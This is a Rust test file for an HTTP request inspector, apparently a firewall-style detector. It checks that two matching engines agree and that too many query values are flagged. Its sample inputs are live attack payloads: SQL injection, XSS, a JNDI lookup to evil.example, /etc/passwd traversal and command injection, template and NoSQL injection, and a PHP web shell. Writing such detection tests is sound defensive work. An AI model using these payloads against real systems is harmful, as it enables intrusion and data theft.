//! A request's budgets: the value cap, and the time in the combined automaton (both
//! indicator engines find the same matches).

use crate::inspect::limits::MAX_VALUES;
use crate::inspect::{HttpRequest, Inspector};

#[test]
fn both_indicator_engines_find_the_same_matches() {
    let w = Inspector::new();
    let mut x: u64 = 42;
    let mut random = |len: usize| -> String {
        (0..len)
            .map(|_| {
                x ^= x << 13;
                x ^= x >> 7;
                x ^= x << 17;
                (b' ' + (x % 95) as u8) as char
            })
            .collect::<String>()
            .to_lowercase()
    };
    let mut values: Vec<String> = [
        "1' union select username,password from users--",
        "<img src=x onerror=alert(1)>",
        "${jndi:ldap://evil.example/a}",
        "../../../../etc/passwd",
        ";cat /etc/passwd",
        "{{7*7}}",
        "{\"$where\": \"sleep(100)\"}",
        "<?php system($_get['c']); ?>",
        "the quick brown fox jumps over the lazy dog",
    ]
    .iter()
    .map(|s| s.to_string())
    .collect();
    values.extend((0..20).map(|i| random(64 + i * 97)));
    for v in &values {
        for jndi_only in [false, true] {
            let mut set = w.indicator_matches(v, false, jndi_only);
            if jndi_only {
                set.retain(|&i| w.jndi_only[i]);
            }
            assert_eq!(set, w.indicator_matches(v, true, jndi_only), "{v:?}");
        }
    }
}

#[test]
fn too_many_values_are_flagged_not_skipped_silently() {
    let w = Inspector::new();
    let mut query = String::new();
    for i in 0..MAX_VALUES {
        use std::fmt::Write as _;
        let _ = write!(query, "a{i}=1&");
    }
    let target = format!("/?{query}x=%3Cscript%3Ealert(1)%3C%2Fscript%3E");
    let r = w.inspect(&HttpRequest {
        path_and_query: &target,
        headers: &[],
        content_type: None,
        body: b"",
    });
    let limit = r
        .findings
        .iter()
        .find(|f| f.indicators == ["inspection_limit"]);
    assert_eq!(limit.map(|f| f.score), Some(7.0));
    // under the limit nothing is flagged
    let r = w.inspect(&HttpRequest {
        path_and_query: "/?a=1&b=2",
        headers: &[],
        content_type: None,
        body: b"",
    });
    assert!(r.findings.is_empty());
}
